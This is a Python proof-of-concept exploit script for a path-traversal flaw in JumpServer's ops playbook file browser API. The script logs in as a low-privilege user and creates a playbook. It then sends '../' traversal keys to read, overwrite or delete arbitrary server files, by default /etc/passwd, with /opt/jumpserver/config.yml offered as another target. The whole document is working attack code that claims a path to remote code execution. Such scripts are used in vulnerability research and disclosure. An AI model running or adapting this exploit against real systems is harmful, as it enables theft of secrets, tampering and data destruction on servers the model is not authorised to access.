"""
PoC: JumpServer Ops Playbook File Browser Path Traversal -> Arbitrary File Read/Write/Delete -> RCE
CWE-22 | End-to-end dynamically verified on a real running JumpServer instance

Endpoint: /api/v1/ops/playbook/<uuid:pk>/file/
Sink: apps/ops/api/playbook.py PlaybookFileBrowserAPIView.get/post/patch/delete

Usage:
    python3 poc_vuln001_playbook_traversal_v2.py <base_url> <username> <password> [--read PATH] [--write PATH --content TEXT] [--delete PATH]

Examples:
    python3 poc_vuln001_playbook_traversal_v2.py https://jumpserver.example.com poc_user 'Passw0rd!' --read /etc/passwd
    python3 poc_vuln001_playbook_traversal_v2.py https://jumpserver.example.com poc_user 'Passw0rd!' --read /opt/jumpserver/config.yml
"""
import argparse
import re
import sys

import requests

requests.packages.urllib3.disable_warnings()


def login(session, base_url, username, password):
    login_page_url = f"{base_url}/core/auth/login/"
    resp = session.get(login_page_url, verify=False)
    m = re.search(r'csrfmiddlewaretoken[^>]*value="([^"]+)"', resp.text)
    if not m:
        print("[-] Failed to extract CSRF token from login page")
        sys.exit(1)
    csrftoken = m.group(1)

    resp = session.post(
        login_page_url,
        data={
            "csrfmiddlewaretoken": csrftoken,
            "username": username,
            "password": password,
            "confirm": "",
        },
        headers={"Referer": login_page_url},
        allow_redirects=True,
        verify=False,
    )
    if "sessionid" not in session.cookies.get_dict() and not any(
        "sessionid" in k for k in session.cookies.get_dict()
    ):
        print(f"[-] Login may have failed, check username/password (final status code {resp.status_code})")
    print(f"[+] Logged in as {username}")
    return session


def create_blank_playbook(session, base_url):
    csrftoken = session.cookies.get("jms_csrftoken") or session.cookies.get("csrftoken")
    resp = session.post(
        f"{base_url}/api/v1/ops/playbooks/",
        json={"name": "poc-traversal", "create_method": "blank"},
        headers={"X-CSRFToken": csrftoken} if csrftoken else {},
        verify=False,
    )
    if resp.status_code not in (200, 201):
        print(f"[-] Failed to create playbook: {resp.status_code} {resp.text[:300]}")
        sys.exit(1)
    pk = resp.json()["id"]
    print(f"[+] Created playbook id={pk} (low-privilege default User role can create)")
    return pk


def traversal_key(target_path, depth=8):
    return ("../" * depth) + target_path.lstrip("/")


def read_arbitrary_file(session, base_url, pk, target_path):
    key = traversal_key(target_path)
    resp = session.get(
        f"{base_url}/api/v1/ops/playbook/{pk}/file/",
        params={"key": key},
        verify=False,
    )
    print(f"[+] GET file/?key={key} -> HTTP {resp.status_code}")
    if resp.status_code == 200:
        print("----- File Content -----")
        print(resp.json().get("content", "")[:3000])
        print("------------------------")
    else:
        print(resp.text[:500])


def write_arbitrary_file(session, base_url, pk, target_path, content):
    csrftoken = session.cookies.get("jms_csrftoken") or session.cookies.get("csrftoken")
    key = traversal_key(target_path)
    resp = session.patch(
        f"{base_url}/api/v1/ops/playbook/{pk}/file/",
        json={"key": key, "content": content},
        headers={"X-CSRFToken": csrftoken} if csrftoken else {},
        verify=False,
    )
    print(f"[+] PATCH file/ key={key} -> HTTP {resp.status_code} {resp.text[:300]}")


def delete_arbitrary_file(session, base_url, pk, target_path):
    csrftoken = session.cookies.get("jms_csrftoken") or session.cookies.get("csrftoken")
    key = traversal_key(target_path)
    resp = session.delete(
        f"{base_url}/api/v1/ops/playbook/{pk}/file/",
        params={"key": key},
        headers={"X-CSRFToken": csrftoken} if csrftoken else {},
        verify=False,
    )
    print(f"[+] DELETE file/?key={key} -> HTTP {resp.status_code} {resp.text[:300]}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("username")
    ap.add_argument("password")
    ap.add_argument("--read", help="absolute path to read, e.g. /etc/passwd or /opt/jumpserver/config.yml")
    ap.add_argument("--write", help="absolute path to write to")
    ap.add_argument("--content", default="# written by poc\n", help="content to write (used with --write)")
    ap.add_argument("--delete", help="absolute path to delete")
    args = ap.parse_args()

    base_url = args.base_url.rstrip("/")
    s = requests.Session()
    login(s, base_url, args.username, args.password)
    pk = create_blank_playbook(s, base_url)

    if args.read:
        read_arbitrary_file(s, base_url, pk, args.read)
    if args.write:
        write_arbitrary_file(s, base_url, pk, args.write, args.content)
    if args.delete:
        delete_arbitrary_file(s, base_url, pk, args.delete)

    if not (args.read or args.write or args.delete):
        read_arbitrary_file(s, base_url, pk, "/etc/passwd")
